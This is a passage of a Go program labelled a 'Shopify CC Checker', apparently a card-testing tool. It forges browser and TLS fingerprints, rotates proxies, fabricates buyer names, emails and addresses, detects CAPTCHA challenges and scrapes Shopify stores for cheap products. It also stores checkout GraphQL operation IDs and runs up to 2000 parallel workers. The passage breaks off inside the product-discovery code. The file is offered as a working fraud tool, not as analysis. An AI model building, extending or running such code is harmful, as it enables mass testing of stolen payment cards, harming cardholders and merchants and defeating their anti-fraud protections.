package main

// Shopify CC Checker - Single-file Go port with multi-layer product & price discovery
// TLS/HTTP2 fingerprint spoofing via bogdanfinn/tls-client

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"math"
	"math/rand"
	"net"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"os"
	"regexp"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	fhttp "github.com/bogdanfinn/fhttp"
	tlsclient "github.com/bogdanfinn/tls-client"
	"github.com/bogdanfinn/tls-client/profiles"
)

const (
	opIDProposal            = "cd1c759d6c8ca754f501a6b4e91684ad8ba1553095acc86b54bb3aa840587dae"
	opIDSubmitForCompletion = "51ea6a6dd873dd6e77892cb78b9f9574626169f1f664e3914f21b280f80ac4d9"
	opIDPollForReceipt      = "658bb809ab07c0463243990c0c79fd8f2eacb112e7ea5c8f2cef6bc7b109127a"
)

type Address struct {
	Address1    string
	City        string
	PostalCode  string
	ZoneCode    string
	CountryCode string
	Phone       string
}

var addressBook = map[string][]Address{
	"US": {
		{"350 Fifth Ave", "New York", "10118", "NY", "US", "2125550100"},
		{"233 S Wacker Dr", "Chicago", "60606", "IL", "US", "3125550147"},
		{"1 Apple Park Way", "Cupertino", "95014", "CA", "US", "4085550100"},
		{"888 Brickell Ave", "Miami", "33131", "FL", "US", "3055550189"},
		{"100 Main St", "Houston", "77002", "TX", "US", "7135550142"},
		{"3180 W Sahara Ave", "Las Vegas", "89102", "NV", "US", "7025550198"},
		{"700 N Brand Blvd", "Glendale", "91203", "CA", "US", "8185550173"},
		{"1600 Pennsylvania Ave", "Washington", "20500", "DC", "US", "2025550100"},
	},
	"CA": {
		{"88 Queen St W", "Toronto", "M5H 2M4", "ON", "CA", "4165550198"},
		{"1055 W Georgia St", "Vancouver", "V6E 3P3", "BC", "CA", "6045550100"},
		{"1000 De La Commune", "Montreal", "H2L 1X3", "QC", "CA", "5145550145"},
		{"10123 99 St NW", "Edmonton", "T5J 3H1", "AB", "CA", "7805550110"},
	},
	"GB": {
		{"221B Baker St", "London", "NW1 6XE", "ENG", "GB", "2079460123"},
		{"1 Piccadilly", "London", "W1J 0DA", "ENG", "GB", "2074990234"},
		{"30 St Mary Axe", "London", "EC3A 8BF", "ENG", "GB", "2070717234"},
		{"12 George St", "Edinburgh", "EH2 2PF", "SCT", "GB", "1315550102"},
		{"5 Park Place", "Cardiff", "CF10 3DP", "WLS", "GB", "2920550191"},
	},
	"AU": {
		{"1 Martin Place", "Sydney", "2000", "NSW", "AU", "291234567"},
		{"120 Collins St", "Melbourne", "3000", "VIC", "AU", "396541234"},
		{"45 Eagle St", "Brisbane", "4000", "QLD", "AU", "732210000"},
		{"250 St Georges Tce", "Perth", "6000", "WA", "AU", "893211234"},
	},
	"IN": {
		{"221B MG Road", "Mumbai", "400001", "MH", "IN", "2222625757"},
		{"15 Brigade Road", "Bangalore", "560001", "KA", "IN", "8022221000"},
		{"10 Connaught Place", "New Delhi", "110001", "DL", "IN", "1123341234"},
		{"32 Anna Salai", "Chennai", "600002", "TN", "IN", "4428415678"},
		{"1 Park St", "Kolkata", "700016", "WB", "IN", "3322001234"},
	},
	"AE": {
		{"Burj Khalifa Tower", "Dubai", "00000", "DU", "AE", "97143231234"},
		{"Al Maryah Island", "Abu Dhabi", "00000", "AZ", "AE", "97126969696"},
		{"Hamdan St 55", "Dubai", "00000", "DU", "AE", "97143551234"},
	},
	"HK": {
		{"88 Queensway", "Admiralty", "999077", "HK", "HK", "85228689111"},
		{"Nathan Road 100", "Kowloon", "999077", "KL", "HK", "85227216688"},
	},
	"CN": {
		{"8 Zhongguancun St", "Beijing", "100080", "11", "CN", "1062512345"},
		{"100 Century Ave", "Shanghai", "200120", "31", "CN", "2150504000"},
	},
	"CH": {
		{"Gotthardstrasse 17", "Zurich", "8002", "ZH", "CH", "442012000"},
		{"Rue du Rhone 48", "Geneva", "1204", "GE", "CH", "227083300"},
	},
	"DE": {
		{"Unter den Linden 77", "Berlin", "10117", "BE", "DE", "3020450"},
		{"Maximilianstr 5", "Munich", "80539", "BY", "DE", "8921230"},
		{"Kaiserstr 10", "Frankfurt", "60311", "HE", "DE", "6921230"},
	},
	"FR": {
		{"1 Ave des Champs-Elysees", "Paris", "75008", "IDF", "FR", "140695000"},
		{"20 Rue de la Paix", "Paris", "75002", "IDF", "FR", "142333333"},
		{"3 Quai Sarrail", "Lyon", "69006", "ARA", "FR", "472406040"},
	},
	"NL": {
		{"Dam 1", "Amsterdam", "1012 JS", "NH", "NL", "2055000200"},
		{"Binnenhof 1A", "The Hague", "2513 AA", "ZH", "NL", "703564434"},
	},
	"SG": {
		{"1 Raffles Place", "Singapore", "048616", "SG", "SG", "65350001"},
		{"8 Marina View", "Singapore", "018960", "SG", "SG", "65350002"},
	},
	"JP": {
		{"2-1 Marunouchi", "Tokyo", "100-0005", "13", "JP", "332138888"},
		{"1-chome Namba", "Osaka", "542-0076", "27", "JP", "662414101"},
	},
	"MX": {
		{"Paseo de la Reforma 505", "Mexico City", "06600", "CMX", "MX", "5555550100"},
		{"Av Constitucion 1065", "Monterrey", "64000", "NLE", "MX", "8183330100"},
	},
	"SE": {{"Drottninggatan 53", "Stockholm", "111 21", "AB", "SE", "86790000"}},
	"NO": {{"Karl Johans Gate 22", "Oslo", "0026", "03", "NO", "22341000"}},
	"DK": {{"Stroget 5", "Copenhagen", "1001", "84", "DK", "33150000"}},
	"NZ": {
		{"1 Queen St", "Auckland", "1010", "AUK", "NZ", "93090000"},
		{"148 Lambton Quay", "Wellington", "6011", "WGN", "NZ", "44990000"},
		{"75 Cashel St", "Christchurch", "8011", "CAN", "NZ", "33660000"},
		{"50 Princes St", "Dunedin", "9016", "OTA", "NZ", "34774000"},
	},
}

var defaultAddresses = []Address{
	{"350 Fifth Ave", "New York", "10118", "NY", "US", "2125550100"},
	{"233 S Wacker Dr", "Chicago", "60606", "IL", "US", "3125550147"},
	{"1 Apple Park Way", "Cupertino", "95014", "CA", "US", "4085550100"},
	{"888 Brickell Ave", "Miami", "33131", "FL", "US", "3055550189"},
}

var currencyToCountry = map[string]string{
	"USD": "US", "GBP": "GB", "CAD": "CA",
	"CHF": "CH", "AUD": "AU", "EUR": "DE",
	"JPY": "JP", "SGD": "SG", "CNY": "CN",
	"NZD": "NZ", "MXN": "MX", "SEK": "SE",
	"NOK": "NO", "DKK": "DK",
	"INR": "IN", "HKD": "HK", "AED": "AE",
}

var deliveryFallbackCC = map[string]string{
	"NZ": "AU", "AU": "US", "GB": "US", "DE": "US",
	"FR": "US", "JP": "US", "IN": "US", "SG": "US",
	"HK": "US", "CN": "US", "AE": "US", "CA": "US",
	"SE": "US", "NO": "US", "DK": "US", "MX": "US",
	"CH": "US",
}

type UAProfile struct {
	UA         string
	ChUA       string
	ChMobile   string
	ChPlatform string
}

var uaProfiles = []UAProfile{
	{"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36", `"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"`, "?0", `"macOS"`},
	{"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36", `"Chromium";v="146", "Google Chrome";v="146", "Not-A.Brand";v="24"`, "?0", `"macOS"`},
	{"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36 Edg/146.0.0.0", `"Chromium";v="146", "Not-A.Brand";v="24", "Microsoft Edge";v="146"`, "?0", `"macOS"`},
	{"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15", "", "", ""},
	{"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Safari/605.1.15", "", "", ""},
	{"Mozilla/5.0 (Macintosh; Intel Mac OS X 13_6_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Safari/605.1.15", "", "", ""},
	{"Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1", "", "", ""},
	{"Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Mobile/15E148 Safari/604.1", "", "", ""},
	{"Mozilla/5.0 (iPhone; CPU iPhone OS 16_7_8 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6.1 Mobile/15E148 Safari/604.1", "", "", ""},
	{"Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/124.0.6367.88 Mobile/15E148 Safari/604.1", "", "", ""},
	{"Mozilla/5.0 (iPad; CPU OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1", "", "", ""},
	{"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36", `"Chromium";v="146", "Google Chrome";v="146", "Not-A.Brand";v="24"`, "?0", `"Windows"`},
	{"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36 Edg/146.0.0.0", `"Chromium";v="146", "Not-A.Brand";v="24", "Microsoft Edge";v="146"`, "?0", `"Windows"`},
	{"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36", `"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"`, "?0", `"Windows"`},
}

var (
	firstNames = []string{
		"James", "John", "Robert", "Michael", "William", "David", "Richard",
		"Joseph", "Thomas", "Charles", "Christopher", "Daniel", "Matthew",
		"Anthony", "Mark", "Donald", "Steven", "Paul", "Andrew", "Kenneth",
		"Joshua", "Kevin", "Brian", "George", "Timothy", "Ronald", "Edward",
		"Jason", "Jeffrey", "Ryan", "Jacob", "Gary", "Nicholas", "Eric",
		"Jonathan", "Stephen", "Larry", "Justin", "Scott", "Brandon",
		"Mary", "Patricia", "Jennifer", "Linda", "Barbara", "Susan", "Jessica",
		"Sarah", "Karen", "Lisa", "Nancy", "Betty", "Margaret", "Sandra",
		"Ashley", "Dorothy", "Kimberly", "Emily", "Donna", "Michelle", "Carol",
		"Amanda", "Melissa", "Deborah", "Stephanie", "Rebecca", "Sharon",
		"Laura", "Cynthia", "Kathleen", "Amy", "Angela", "Shirley", "Anna",
		"Brenda", "Pamela", "Emma", "Nicole", "Helen", "Samantha", "Katherine",
		"Christine", "Debra", "Rachel", "Carolyn", "Janet", "Catherine", "Maria",
	}
	lastNames = []string{
		"Smith", "Johnson", "Williams", "Brown", "Jones", "Garcia", "Miller",
		"Davis", "Rodriguez", "Martinez", "Hernandez", "Lopez", "Gonzalez",
		"Wilson", "Anderson", "Thomas", "Taylor", "Moore", "Jackson", "Martin",
		"Lee", "Perez", "Thompson", "White", "Harris", "Sanchez", "Clark",
		"Ramirez", "Lewis", "Robinson", "Walker", "Young", "Allen", "King",
		"Wright", "Scott", "Torres", "Nguyen", "Hill", "Flores", "Green",
		"Adams", "Nelson", "Baker", "Hall", "Rivera", "Campbell", "Mitchell",
		"Carter", "Roberts", "Turner", "Phillips", "Evans", "Collins", "Stewart",
		"Morris", "Murphy", "Cook", "Rogers", "Gutierrez", "Ortiz", "Morgan",
		"Cooper", "Peterson", "Bailey", "Reed", "Kelly", "Howard", "Ramos",
		"Kim", "Cox", "Ward", "Richardson", "Watson", "Brooks", "Chavez",
		"Wood", "James", "Bennett", "Gray", "Mendoza", "Ruiz", "Hughes",
		"Price", "Butler", "Foster", "Bryant", "Alexander", "Russell", "Griffin",
		"Diaz", "Hayes", "Myers", "Ford", "Hamilton", "Graham", "Sullivan",
	}
	emailDomains = []string{
		"gmail.com", "yahoo.com", "outlook.com", "hotmail.com",
		"icloud.com", "me.com", "mac.com",
		"protonmail.com", "pm.me",
		"aol.com", "live.com", "msn.com",
	}
	acceptLangs = []string{
		"en-US,en;q=0.9",
		"en-GB,en;q=0.9,en-US;q=0.8",
		"en-US,en;q=0.8,en-GB;q=0.6",
	}
)

var apiStartTime = time.Now()

var (
	sites        []string
	sitesAtom    atomic.Value
	sitesMu      sync.RWMutex
	binCache     sync.Map
	productCache sync.Map // domain -> cachedProductEntry
	pciSemaphore = make(chan struct{}, 500)
	tlsProfiles  = []profiles.ClientProfile{
		profiles.Chrome_120,
		profiles.Chrome_124,
		profiles.Chrome_131,
		profiles.Firefox_120,
		profiles.Safari_IOS_17_0,
	}
)

type cachedProductEntry struct {
	res       *ProductResult
	expiresAt time.Time
}

var workerSem = make(chan struct{}, maxWorkers)
var activeWorkers atomic.Int64

const (
	maxWorkers          = 2000
	batchWorkers        = 1000
	maxRetries          = 5
	httpTimeoutSec      = 15
	vaultTimeoutSec     = 18
	maxIdleConnsPerHost = 200
	maxConnsPerHost     = 0
)

func pickUAProfile() UAProfile { return uaProfiles[rand.Intn(len(uaProfiles))] }

func pickAddr(rawURL string) Address {
	u, err := url.Parse(rawURL)
	tld := ""
	if err == nil {
		parts := strings.Split(u.Hostname(), ".")
		if len(parts) > 0 {
			tld = strings.ToUpper(parts[len(parts)-1])
		}
	}
	if addrs, ok := addressBook[tld]; ok {
		return addrs[rand.Intn(len(addrs))]
	}
	return defaultAddresses[rand.Intn(len(defaultAddresses))]
}

func pickAddrByCountry(cc string) Address {
	if addrs, ok := addressBook[strings.ToUpper(cc)]; ok {
		return addrs[rand.Intn(len(addrs))]
	}
	return defaultAddresses[rand.Intn(len(defaultAddresses))]
}

func detectCurrencyByDomain(rawURL string) string {
	u, err := url.Parse(rawURL)
	host := strings.ToLower(rawURL)
	if err == nil && u.Hostname() != "" {
		host = strings.ToLower(u.Hostname())
	}
	suffixMap := []struct {
		suffix string
		curr   string
	}{
		{".co.uk", "GBP"}, {".uk", "GBP"},
		{".com.au", "AUD"}, {".au", "AUD"},
		{".co.nz", "NZD"}, {".nz", "NZD"},
		{".ca", "CAD"},
		{".de", "EUR"}, {".fr", "EUR"}, {".it", "EUR"}, {".es", "EUR"},
		{".pt", "EUR"}, {".fi", "EUR"}, {".nl", "EUR"}, {".at", "EUR"},
		{".be", "EUR"}, {".ie", "EUR"}, {".gr", "EUR"}, {".eu", "EUR"},
		{".ch", "CHF"},
		{".se", "SEK"}, {".no", "NOK"}, {".dk", "DKK"},
		{".pl", "PLN"},
		{".jp", "JPY"}, {".sg", "SGD"}, {".hk", "HKD"}, {".cn", "CNY"},
		{".in", "INR"}, {".ae", "AED"}, {".mx", "MXN"},
		{".br", "BRL"}, {".ar", "ARS"}, {".cl", "CLP"}, {".co", "COP"},
		{".co.za", "ZAR"}, {".co.kr", "KRW"},
	}
	for _, item := range suffixMap {
		if strings.HasSuffix(host, item.suffix) {
			return item.curr
		}
	}
	return "USD"
}

func randomName() (string, string) {
	return firstNames[rand.Intn(len(firstNames))], lastNames[rand.Intn(len(lastNames))]
}

func generateEmail(first, last string) string {
	n := rand.Intn(999) + 1
	variants := []string{
		strings.ToLower(first) + "." + strings.ToLower(last),
		strings.ToLower(first) + strings.ToLower(last),
		strings.ToLower(first) + strings.ToLower(last) + strconv.Itoa(n),
		strings.ToLower(string(first[0])) + strings.ToLower(last),
		strings.ToLower(string(first[0])) + strings.ToLower(last) + strconv.Itoa(n),
		strings.ToLower(first) + "_" + strings.ToLower(last),
		strings.ToLower(last) + "." + strings.ToLower(first),
	}
	return variants[rand.Intn(len(variants))] + "@" + emailDomains[rand.Intn(len(emailDomains))]
}

func buildProxyURL(proxyStr string) string {
	if proxyStr == "" {
		return ""
	}
	s := strings.TrimSpace(proxyStr)
	if strings.HasPrefix(s, "http://") || strings.HasPrefix(s, "https://") || strings.HasPrefix(s, "socks") {
		return s
	}
	parts := strings.Split(s, ":")
	switch len(parts) {
	case 2:
		return "http://" + s
	case 4:
		return fmt.Sprintf("http://%s:%s@%s:%s", parts[2], parts[3], parts[0], parts[1])
	case 3:
		return "http://" + s
	}
	return "http://" + s
}

func extractBetween(text, start, end string) string {
	idx := strings.Index(text, start)
	if idx == -1 {
		return ""
	}
	rest := text[idx+len(start):]
	idx2 := strings.Index(rest, end)
	if idx2 == -1 {
		return ""
	}
	return rest[:idx2]
}

func isCaptchaRequired(text string) bool {
	up := strings.ToUpper(text)
	for _, kw := range []string{
		"CAPTCHA_REQUIRED",
		`"CODE":"CAPTCHA_REQUIRED"`,
		"CAPTCHA CHALLENGE",
		"HCAPTCHA",
		"H-CAPTCHA",
		"RECAPTCHA",
		"G-RECAPTCHA",
		"TURNSTILE",
		"CF-CHALLENGE",
		"CHALLENGE-PLATFORM",
		"VERIFY YOU ARE HUMAN",
		"BOT_CHALLENGE",
	} {
		if strings.Contains(up, kw) {
			return true
		}
	}
	return false
}

func sanitizeMsg(msg string) string {
	if isCaptchaRequired(msg) {
		return "CAPTCHA_REQUIRED"
	}
	return strings.TrimSpace(msg)
}

var _codeRe = regexp.MustCompile(`(?i)(PAYMENTS_[A-Z_]+|CARD_[A-Z_]+|[A-Z]+_[A-Z]+_[A-Z_]+|[A-Z]+_[A-Z_]+)`)
var _codeRe2 = regexp.MustCompile(`(?i)code["']?\s*[:=]\s*["']?([^"',]+)["']?`)

var genericCodes = map[string]bool{
	"UNKNOWN": true, "UNKNOWN_ERROR": true, "GENERIC_ERROR": true,
	"PAYMENT_FAILED": true, "ERROR": true, "FAILED": true,
}

func extractCleanResponse(msg string) string {
	if msg == "" {
		return "UNKNOWN_ERROR"
	}
	up := strings.ToUpper(strings.TrimSpace(msg))
	if genericCodes[up] {
		return "CARD_DECLINED"
	}
	if m := _codeRe.FindString(msg); m != "" && strings.Contains(m, "_") && len(m) < 50 {
		cleaned := strings.Trim(m, `{}:'" `)
		if genericCodes[strings.ToUpper(cleaned)] {
			return "CARD_DECLINED"
		}
		return cleaned
	}
	if ms := _codeRe2.FindStringSubmatch(msg); len(ms) > 1 {
		v := strings.TrimSpace(ms[1])
		if strings.Contains(v, "_") && len(v) < 50 {
			if genericCodes[strings.ToUpper(v)] {
				return "CARD_DECLINED"
			}
			return v
		}
	}
	if len(msg) > 50 {
		return msg[:50]
	}
	return msg
}

func parseHostname(rawURL string) string {
	u, err := url.Parse(rawURL)
	if err != nil {
		return rawURL
	}
	return u.Hostname()
}

func isValidPositivePrice(p string) bool {
	s := strings.TrimSpace(strings.ReplaceAll(p, ",", ""))
	if s == "" || s == "?" || s == "<nil>" {
		return false
	}
	v, err := strconv.ParseFloat(s, 64)
	return err == nil && v > 0
}

func formatPositivePrice(p string) string {
	s := strings.TrimSpace(strings.ReplaceAll(p, ",", ""))
	v, err := strconv.ParseFloat(s, 64)
	if err != nil || v <= 0 {
		return ""
	}
	return fmt.Sprintf("%.2f", v)
}

func newTLSClient(proxyURL string) (tlsclient.HttpClient, error) {
	profile := tlsProfiles[rand.Intn(len(tlsProfiles))]
	idleTimeout := 60 * time.Second
	opts := []tlsclient.HttpClientOption{
		tlsclient.WithTimeoutSeconds(httpTimeoutSec),
		tlsclient.WithClientProfile(profile),
		tlsclient.WithRandomTLSExtensionOrder(),
		tlsclient.WithInsecureSkipVerify(),
		tlsclient.WithCookieJar(tlsclient.NewCookieJar()),
		tlsclient.WithTransportOptions(&tlsclient.TransportOptions{
			MaxIdleConns:        maxIdleConnsPerHost * 2,
			MaxIdleConnsPerHost: maxIdleConnsPerHost,
			MaxConnsPerHost:     maxConnsPerHost,
			IdleConnTimeout:     &idleTimeout,
		}),
	}
	if proxyURL != "" {
		opts = append(opts, tlsclient.WithProxyUrl(proxyURL))
	}
	return tlsclient.NewHttpClient(tlsclient.NewNoopLogger(), opts...)
}

func doGQLRequest(client tlsclient.HttpClient, gqlURL string, params map[string]string, headers map[string]string, body map[string]interface{}) (int, string, error) {
	bodyBytes, _ := json.Marshal(body)

	buildReq := func() (*fhttp.Request, error) {
		req, err := fhttp.NewRequest("POST", gqlURL, bytes.NewReader(bodyBytes))
		if err != nil {
			return nil, err
		}
		req.Header = fhttp.Header{
			"content-type": []string{"application/json"},
			"accept":       []string{"application/json, text/plain, */*"},
			fhttp.HeaderOrderKey: []string{
				"content-type", "accept", "accept-language",
				"origin", "referer", "user-agent",
				"sec-ch-ua", "sec-ch-ua-mobile", "sec-ch-ua-platform",
				"sec-fetch-dest", "sec-fetch-mode", "sec-fetch-site",
				"shopify-checkout-client", "shopify-checkout-source",
				"x-checkout-one-session-token",
				"x-checkout-web-build-id", "x-checkout-web-deploy-stage",
				"x-checkout-web-server-handling", "x-checkout-web-server-rendering",
				"x-checkout-web-source-id",
			},
		}
		for k, v := range headers {
			req.Header.Set(k, v)
		}
		if len(params) > 0 {
			q := req.URL.Query()
			for k, v := range params {
				q.Set(k, v)
			}
			req.URL.RawQuery = q.Encode()
		}
		return req, nil
	}

	doOnce := func() (int, string, error) {
		req, err := buildReq()
		if err != nil {
			return 0, "", err
		}
		resp, err := client.Do(req)
		if err != nil {
			return 0, "", err
		}
		defer resp.Body.Close()
		rb, _ := io.ReadAll(resp.Body)
		return resp.StatusCode, string(rb), nil
	}

	sc, txt, err := doOnce()
	if err == nil && (sc == 429 || sc == 503) {
		time.Sleep(time.Duration(800+rand.Intn(800)) * time.Millisecond)
		sc, txt, err = doOnce()
	}
	return sc, txt, err
}

// Product & Price Discovery (Multi-Layer for Updated Shopify Storefronts)

type ProductResult struct {
	Site             string
	Price            string
	Currency         string
	VariantID        string
	RequiresShipping bool
}

var skipProductTypes = map[string]bool{
	"gift card": true, "gift cards": true, "gift_card": true, "gift_cards": true,
	"e-gift card": true, "egift card": true, "donation": true, "e-gift": true, "egift": true,
}
var skipHandleKeywords = []string{"gift-card", "giftcard", "gift_card", "e-gift", "egift", "donation"}

func httpGetSimple(client tlsclient.HttpClient, targetURL, referer string, timeout time.Duration) (int, []byte, error) {
	uap := uaProfiles[rand.Intn(len(uaProfiles))]
	req, err := fhttp.NewRequest("GET", targetURL, nil)
	if err != nil {
		return 0, nil, err
	}
	req.Header = fhttp.Header{
		"user-agent":      []string{uap.UA},
		"accept":          []string{"application/json, text/html, text/javascript, */*; q=0.8"},
		"accept-language": []string{"en-US,en;q=0.9"},
		"referer":         []string{referer},
		fhttp.HeaderOrderKey: []string{
			"user-agent", "accept", "accept-language", "referer",
			"sec-ch-ua", "sec-ch-ua-mobile", "sec-ch-ua-platform",
		},
	}
	if uap.ChUA != "" {
		req.Header.Set("sec-ch-ua", uap.ChUA)
		req.Header.Set("sec-ch-ua-mobile", uap.ChMobile)
		req.Header.Set("sec-ch-ua-platform", uap.ChPlatform)
	}
	ctx, cancel := context.WithTimeout(context.Background(), timeout)
	defer cancel()
	req = req.WithContext(ctx)

	resp, err := client.Do(req)
	if err != nil {
		return 0, nil, err
	}
	defer resp.Body.Close()

	if resp.StatusCode == 429 || resp.StatusCode == 503 {
		io.Copy(io.Discard, resp.Body)
		time.Sleep(time.Duration(600+rand.Intn(700)) * time.Millisecond)
		req2, _ := fhttp.NewRequest("GET", targetURL, nil)
		req2.Header = req.Header
		ctx2, cancel2 := context.WithTimeout(context.Background(), timeout)
		defer cancel2()
		req2 = req2.WithContext(ctx2)
		resp2, err2 := client.Do(req2)
		if err2 != nil {
			return 0, nil, err2
		}
		defer resp2.Body.Close()
		b2, _ := io.ReadAll(resp2.Body)
		return resp2.StatusCode, b2, nil
	}

	b, _ := io.ReadAll(resp.Body)
	return resp.StatusCode, b, nil
}

func scanProductsSlice(domain, curr string, products []map[string]interface{}, physicalOnly bool) *ProductResult {
	bestPrice := float64(-1)
	var best *ProductResult

	for _, prod := range products {
		ptype := strings.ToLower(fmt.Sprintf("%v", prod["product_type"]))
		handle := strings.ToLower(fmt.Sprintf("%v", prod["handle"]))
		if skipProductTypes[ptype] {
			continue
		}
		skip := false
		for _, kw := range skipHandleKeywords {
			if strings.Contains(handle, kw) {
				skip = true
				break
			}
		}
		if skip {
			continue
		}
		variants, _ := prod["variants"].([]interface{})
		for _, v := range variants {
			vm, ok := v.(map[string]interface{})
			if !ok {
				continue
			}
			if avail, ok := vm["available"].(bool); ok && !avail {
				continue
			}
			if rsp, ok := vm["requires_selling_plan"].(bool); ok && rsp {
				continue
			}
			ships := true
			if rs, ok := vm["requires_shipping"].(bool); ok {
				ships = rs
			}
			if physicalOnly && !ships {
				continue
			}
			priceStr := strings.ReplaceAll(fmt.Sprintf("%v", vm["price"]), ",", "")
			price, err := strconv.ParseFloat(priceStr, 64)
			if err != nil || price <= 0 {
				continue
			}
			if bestPrice < 0 || price < bestPrice {
				bestPrice = price
				vidStr := ""
				switch vid := vm["id"].(type) {
				case float64:
					vidStr = strconv.FormatInt(int64(vid), 10)
				case json.Number:
					vidStr = vid.String()
				default:
					vidStr = fmt.Sprintf("%v", vid)
				}
				if vidStr != "" && vidStr != "<nil>" {
					best = &ProductResult{
						Site:             domain,
						Price:            fmt.Sprintf("%.2f", price),
						Currency:         curr,
						VariantID:        vidStr,
						RequiresShipping: ships,
					}
				}
			}
		}
	}
	return best
}

func extractCurrencyFromHTML(htmlStr, fallbackCurr string) string {
	if m := regexp.MustCompile(`"currency"\s*:\s*"([A-Z]{3})"`).FindStringSubmatch(htmlStr); len(m) > 1 {
		return m[1]
	}
	if m := regexp.MustCompile(`Shopify\.currency\s*=\s*\{[^}]*"active"\s*:\s*"([A-Z]{3})"`).FindStringSubmatch(htmlStr); len(m) > 1 {
		return m[1]
	}
	if m := regexp.MustCompile(`"currencyCode"\s*:\s*"([A-Z]{3})"`).FindStringSubmatch(htmlStr); len(m) > 1 {
		return m[1]
	}
	return fallbackCurr
}

func fetchProductsViaFallbacks(client tlsclient.HttpClient, domain, curr string, physicalOnly bool) *ProductResult {
	base := strings.TrimRight(domain, "/")

	// Layer A: /products.json & /collections/all/products.json
	jsonEndpoints := []string{
		base + "/products.json?limit=250",
		base + "/collections/all/products.json?limit=250",
	}
	for _, ep := range jsonEndpoints {
		sc, body, err := httpGetSimple(client, ep, base+"/", 12*time.Second)
		if err == nil && sc == 200 && len(body) > 0 {
			var data map[string]interface{}
			if json.Unmarshal(body, &data) == nil {
				if prodsRaw, ok := data["products"].([]interface{}); ok && len(prodsRaw) > 0 {
					var prods []map[string]interface{}
					for _, p := range prodsRaw {
						if pm, ok := p.(map[string]interface{}); ok {
							prods = append(prods, pm)
						}
					}
					if hit := scanProductsSlice(base, curr, prods, physicalOnly); hit != nil {
						return hit
					}
				}
			}
		}
	}

	// Layer B: Predictive Search API (/search/suggest.json) -> /products/<handle>.js
	handles := make([]string, 0, 6)
	seenHandle := map[string]bool{}
	addHandle := func(h string) {
		h = strings.TrimSpace(h)
		if h == "" {
			return
		}
		if !strings.HasPrefix(h, "/products/") {
			h = "/products/" + strings.TrimPrefix(h, "/")
		}
		if idx := strings.IndexAny(h, "?#"); idx != -1 {
			h = h[:idx]
		}
		low := strings.ToLower(h)
		for _, kw := range skipHandleKeywords {
			if strings.Contains(low, kw) {
				return
			}
		}
		if !seenHandle[h] && len(handles) < 6 {
			seenHandle[h] = true
			handles = append(handles, h)
		}
	}

	for _, qTerm := range []string{"a", "e"} {
		sugURL := fmt.Sprintf("%s/search/suggest.json?q=%s&resources[type]=product&resources[limit]=10", base, qTerm)
		sc, body, err := httpGetSimple(client, sugURL, base+"/", 10*time.Second)
		if err == nil && sc == 200 && len(body) > 0 {
			var sd map[string]interface{}
			if json.Unmarshal(body, &sd) == nil {
				prods := navSlice(sd, "resources", "results", "products")
				for _, p := range prods {
					if pm, ok := p.(map[string]interface{}); ok {
						if uStr := fmt.Sprintf("%v", pm["url"]); uStr != "" && uStr != "<nil>" {
							addHandle(uStr)
						} else if hStr := fmt.Sprintf("%v", pm["handle"]); hStr != "" && hStr != "<nil>" {
							addHandle(hStr)
						}
					}
				}
			}
		}
		if len(handles) >= 4 {
			break
		}
	}

	// Layer C: Homepage / Collections HTML scraping for /products/<handle> & currency
	htmlPages := []string{base + "/", base + "/collections/all"}
	for _, pageURL := range htmlPages {
		sc, body, err := httpGetSimple(client, pageURL, base+"/", 10*time.Second)
		if err == nil && sc == 200 && len(body) > 0 {
			htmlStr := string(body)
			curr = extractCurrencyFromHTML(htmlStr, curr)
			reHandles := regexp.MustCompile(`href=["'](?:https?://[^"']+)?(/products/[a-zA-Z0-9_-]+)`)
			for _, m := range reHandles.FindAllStringSubmatch(htmlStr, 15) {
				if len(m) > 1 {
					addHandle(m[1])
				}
			}
		}
		if len(handles) >= 4 {
			break
		}
	}

	// Probe discovered product handles via /products/<handle>.js (returns exact VariantID & price in cents)
	var bestFromJS *ProductResult
	bestPriceJS := float64(-1)
	for _, h := range handles {
		jsURL := base + h + ".js"
		sc, body, err := httpGetSimple(client, jsURL, base+h, 10*time.Second)
		if err != nil || sc != 200 || len(body) == 0 {
			continue
		}
		var pdata map[string]interface{}
		if json.Unmarshal(body, &pdata) != nil {
			continue
		}
		ptype := strings.ToLower(fmt.Sprintf("%v", pdata["type"]))
		if skipProductTypes[ptype] {
			continue
		}
		variants, _ := pdata["variants"].([]interface{})
		for _, v := range variants {
			vm, ok := v.(map[string]interface{})
			if !ok {
				continue
			}
			if avail, ok := vm["available"].(bool); ok && !avail {
				continue
			}
			ships := true
